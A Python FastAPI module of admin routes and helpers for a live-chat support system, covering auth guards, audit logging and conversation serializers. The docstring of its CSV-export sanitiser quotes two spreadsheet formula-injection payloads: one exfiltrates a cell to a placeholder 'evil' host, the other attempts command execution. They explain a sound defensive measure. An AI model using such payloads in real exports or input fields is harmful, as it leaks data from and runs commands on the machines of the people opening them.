"""Shared router instance and helpers for the admin route package."""
from __future__ import annotations
import csv
import io
import json
from datetime import datetime, timedelta
from fastapi import APIRouter, Depends, HTTPException, WebSocket, WebSocketDisconnect, Request
from fastapi.responses import StreamingResponse
from pydantic import BaseModel
from typing import Optional, Dict, Any, List

from peewee import fn
try:
    import openpyxl
    _HAS_OPENPYXL = True
except ImportError:
    _HAS_OPENPYXL = False
from ...database import (
    Agent, Conversation, Message, CannedResponse,
    Tag, ConversationTag, BlacklistedIP, BanAppeal, Rating, WorkSchedule, Bot, BotRule, Setting,
    Note, WebhookConfig, VisitorPageView, VisitorField, AuditLog, OfflineMessage,
    Form, FormField, FormSubmission, Contact,
)
from ... import bot_matcher
from ...webhook_sender import fire_event
from ...auth import (
    hash_password, verify_password, create_token, decode_token, _bearer,
    get_current_agent, require_admin, require_permission, verify_ws_token,
    agent_permissions, validate_password_strength, PERMISSIONS,
    check_login_rate, record_login_failure, reset_login_rate, _DUMMY_HASH,
)
from ...ws_manager import manager
from ...config import config
from ... import seclog
from ... import sla
from ... import department_cache
from ... import agent_lookup

def _global_auth(
    request: Request,
    creds=Depends(_bearer),
) -> None:
    """Router-level guard applied to every /api/admin/* endpoint.

    POST /api/admin/login and POST /api/admin/login/2fa are explicitly
    whitelisted — they authenticate by checking credentials (password, then
    a pending-2fa token + TOTP/backup code) rather than a bearer session
    token, so they must be reachable without one.
    Every other admin endpoint raises 401 if no valid JWT is present,
    acting as a safety-net for any endpoint that accidentally omits its own
    Depends(get_current_agent).  Endpoints that declare their own
    require_permission / require_admin still run those checks on top of this.
    """
    if request.method == "POST" and request.url.path in ("/api/admin/login", "/api/admin/login/2fa"):
        return  # these endpoints handle their own auth
    if not creds:
        raise HTTPException(status_code=401, detail="Not authenticated")
    decode_token(creds.credentials)  # raises 401 if token is invalid/expired


def _global_lockdown_gate(request: Request) -> None:
    """Router-level guard for the operator-triggered emergency lockdown
    (server/admin_lockdown.py). Deliberately has NO exempt paths — a
    lockdown means nobody gets into /api/admin/* at all, login included,
    until it's lifted from the terminal control panel. Runs before
    _global_auth so an expired/garbage bearer token during a lockdown still
    surfaces the lockdown message, not an unrelated 401.
    """
    from ... import admin_lockdown
    if admin_lockdown.is_locked():
        raise HTTPException(
            status_code=503,
            detail="The admin panel has been locked by an operator. Contact your administrator.",
        )


router = APIRouter(
    prefix="/api/admin",
    dependencies=[Depends(_global_lockdown_gate), Depends(_global_auth)],
)


def _audit(agent_name: str, action: str, target_type: str = "", target_id: int = None, details: str = ""):
    AuditLog.create(agent_name=agent_name, action=action, target_type=target_type, target_id=target_id, details=details)


def _csv_safe(value):
    """Neutralise spreadsheet formula injection in exported cells.

    visitor_name / email / message content / page_url are all visitor-
    controlled and written verbatim into CSV/XLSX exports. A cell that begins
    with = + - @ (or a leading tab/CR) is interpreted as a FORMULA when the
    export is opened in Excel / LibreOffice / Google Sheets — e.g. a visitor
    name of =HYPERLINK("http://evil/?"&A1) silently exfiltrates an adjacent
    cell, or =cmd|'/c calc'!A1 attempts command execution. Prefixing a single
    quote forces the spreadsheet to treat the value as plain text. Non-string
    values (ints, etc.) are returned untouched.
    """
    if isinstance(value, str) and value and value[0] in ("=", "+", "-", "@", "\t", "\r"):
        return "'" + value
    return value


def _was_set(model: BaseModel, field: str) -> bool:
    """True if `field` was explicitly present in the incoming request payload.

    Plain `getattr(model, field) is not None` can't tell "the client didn't
    send this field" apart from "the client sent it as null on purpose" —
    which matters for fields like department_id (null = no department) or
    similarity_threshold (null = use the default). Without this check, a
    PATCH that explicitly clears such a field back to null is silently
    ignored because it looks identical to "field omitted".
    """
    fields_set = getattr(model, "model_fields_set", None)  # pydantic v2
    if fields_set is None:
        fields_set = getattr(model, "__fields_set__", set())  # pydantic v1
    return field in fields_set


def _conv_tags(conv_id: int) -> list:
    rows = (ConversationTag.select(ConversationTag, Tag)
            .join(Tag)
            .where(ConversationTag.conversation_id == conv_id))
    return [{"id": r.tag.id, "name": r.tag.name, "color": r.tag.color} for r in rows]


def _conv_rating(conv_id: int):
    r = Rating.get_or_none(Rating.conversation_id == conv_id)
    if r:
        return {"score": r.score, "comment": r.comment, "created_at": r.created_at.isoformat()}
    return None


def _dept_dict(conv: Conversation):
    d = department_cache.get(getattr(conv, "department_id", None))
    if not d:
        return None
    return {"id": d.id, "name": d.name, "color": d.color, "icon": d.icon}


def _contacts_by_id(contact_ids) -> Dict[int, Contact]:
    if not contact_ids:
        return {}
    return {c.id: c for c in Contact.select().where(Contact.id.in_(contact_ids))}


def _contact_dict(conv: Conversation, contacts_by_id: Optional[Dict[int, Contact]] = None):
    """Cosmetic, non-load-bearing summary of conv.contact for the admin UI —
    the Contacts section (server/contacts.py) is the canonical source. Null
    for conversations whose contact_id hasn't been backfilled/set yet."""
    cid = getattr(conv, "contact_id", None)
    if not cid:
        return None
    c = contacts_by_id.get(cid) if contacts_by_id is not None else Contact.get_or_none(Contact.id == cid)
    if not c:
        return None
    return {"id": c.id, "name": c.name, "email": c.email}


def _msg_dicts_batch(msgs: List[Message]) -> List[dict]:
    """Same shape as _msg_dict, for a whole list: one Agent query total
    (via agent_lookup) instead of one per agent-authored message, and
    department lookups served from department_cache instead of a query."""
    agents_by_id = agent_lookup.bulk_agent_senders(msgs)
    out = []
    for msg in msgs:
        avatar_color = None
        department_name = None
        if msg.sender_type == "agent" and msg.sender_id and msg.sender_id.isdigit():
            a = agents_by_id.get(int(msg.sender_id))
            if a:
                avatar_color = a.avatar_color
                dept = department_cache.get(a.department_id)
                if dept:
                    department_name = dept.name
        out.append({
            "id": msg.id,
            "sender_type": msg.sender_type,
            "sender_name": msg.sender_name,
            "content": msg.content,
            "file_url": msg.file_url,
            "file_name": msg.file_name,
            "file_size": msg.file_size,
            "is_read": msg.is_read,
            "is_delivered": msg.is_delivered,
            "created_at": msg.created_at.isoformat(),
            "_avatar_color": avatar_color,
            "_department_name": department_name,
        })
    return out


def _msg_dict(msg: Message) -> dict:
    return _msg_dicts_batch([msg])[0]


def _conv_full(conv: Conversation) -> dict:
    msgs = list(Message.select().where(Message.conversation == conv).order_by(Message.created_at))
    assigned = None
    if conv.assigned_to_id:
        a = Agent.get_or_none(Agent.id == conv.assigned_to_id)
        if a:
            assigned = {"id": a.id, "username": a.username, "display_name": a.display_name}
    return {
        "id": conv.id,
        "visitor_id": conv.visitor_id,
        "visitor_name": conv.visitor_name,
        "visitor_email": conv.visitor_email,
        "visitor_email_verified": conv.visitor_email_verified,
        "status": conv.status,
        "assigned_to": assigned,
        "page_url": conv.page_url,
        "site_name": conv.site_name,
        "created_at": conv.created_at.isoformat(),
        "updated_at": conv.updated_at.isoformat(),
        "visitor_online": manager.visitor_online(conv.visitor_id),
        "messages": _msg_dicts_batch(msgs),
        "unread_count": sum(1 for m in msgs if not m.is_read and m.sender_type == "visitor"),
        "tags": _conv_tags(conv.id),
        "rating": _conv_rating(conv.id),
        "ip_address": getattr(conv, "ip_address", ""),
        "user_agent": getattr(conv, "user_agent", ""),
        "country": getattr(conv, "country", ""),
        "city": getattr(conv, "city", ""),
        "language": getattr(conv, "language", ""),
        "priority": getattr(conv, "priority", "normal"),
        "department": _dept_dict(conv),
        "channel": getattr(conv, "channel", "website"),
        "sla": sla.compute_sla_status(conv),
        "contact": _contact_dict(conv),
    }


def _conv_summaries_batch(convs: List[Conversation]) -> List[dict]:
    """Conversation summary dicts (as shown in list views) for a whole list
    of conversations: a fixed number of queries total instead of ~5 queries
    per conversation (last message,
    unread count, assigned agent, tags, department each repeated per row).

    "Last message per conversation" is done as two queries rather than a
    correlated subquery or window function: MAX(id) per conversation (id is
    a monotonically increasing AutoField, so this is a safe, portable proxy
    for "most recent") to get the winning ids, then one fetch of those exact
    Message rows. This keeps the query plain SQL that runs the same on all
    three supported backends (SQLite, Postgres, MySQL).
    """
    if not convs:
        return []
    conv_ids = [c.id for c in convs]

    last_id_rows = (Message
                    .select(Message.conversation, fn.MAX(Message.id).alias("last_id"))
                    .where(Message.conversation_id.in_(conv_ids))
                    .group_by(Message.conversation))
    last_ids = [r.last_id for r in last_id_rows]
    last_msgs = list(Message.select().where(Message.id.in_(last_ids))) if last_ids else []
    last_msg_by_conv = dict(zip((m.conversation_id for m in last_msgs), _msg_dicts_batch(last_msgs)))

    # Aggregate-only — select just the grouping/count columns so this never
    # touches Message.content (an EncryptedTextField; no need to decrypt
    # bodies we're not returning).
    unread_rows = (Message
                   .select(Message.conversation, fn.COUNT(Message.id).alias("cnt"))
                   .where(
                       Message.conversation_id.in_(conv_ids),
                       Message.sender_type == "visitor",
                       Message.is_read == False,
                   )
                   .group_by(Message.conversation))
    unread_by_conv = {r.conversation_id: r.cnt for r in unread_rows}

    agent_ids = {c.assigned_to_id for c in convs if c.assigned_to_id}
    agents_by_id = {a.id: a for a in Agent.select().where(Agent.id.in_(agent_ids))} if agent_ids else {}

    contact_ids = {c.contact_id for c in convs if c.contact_id}
    contacts_by_id = _contacts_by_id(contact_ids)

    tag_rows = (ConversationTag.select(ConversationTag, Tag)
                .join(Tag)
                .where(ConversationTag.conversation_id.in_(conv_ids)))
    tags_by_conv: Dict[int, list] = {}
    for r in tag_rows:
        tags_by_conv.setdefault(r.conversation_id, []).append(
            {"id": r.tag.id, "name": r.tag.name, "color": r.tag.color}
        )

    out = []
    for conv in convs:
        assigned = None
        if conv.assigned_to_id:
            a = agents_by_id.get(conv.assigned_to_id)
            if a:
                assigned = {"id": a.id, "username": a.username, "display_name": a.display_name}
        out.append({
            "id": conv.id,
            "visitor_id": conv.visitor_id,
            "visitor_name": conv.visitor_name,
            "visitor_email": conv.visitor_email,
            "status": conv.status,
            "assigned_to": assigned,
            "page_url": conv.page_url,
            "created_at": conv.created_at.isoformat(),
            "updated_at": conv.updated_at.isoformat(),
            "visitor_online": manager.visitor_online(conv.visitor_id),
            "unread_count": unread_by_conv.get(conv.id, 0),
            "last_message": last_msg_by_conv.get(conv.id),
            "tags": tags_by_conv.get(conv.id, []),
            "ip_address": getattr(conv, "ip_address", ""),
            "country": getattr(conv, "country", ""),
            "city": getattr(conv, "city", ""),
            "language": getattr(conv, "language", ""),
            "priority": getattr(conv, "priority", "normal"),
            "department": _dept_dict(conv),
            "channel": getattr(conv, "channel", "website"),
            "sla": sla.compute_sla_status(conv),
            "contact": _contact_dict(conv, contacts_by_id),
        })
    return out

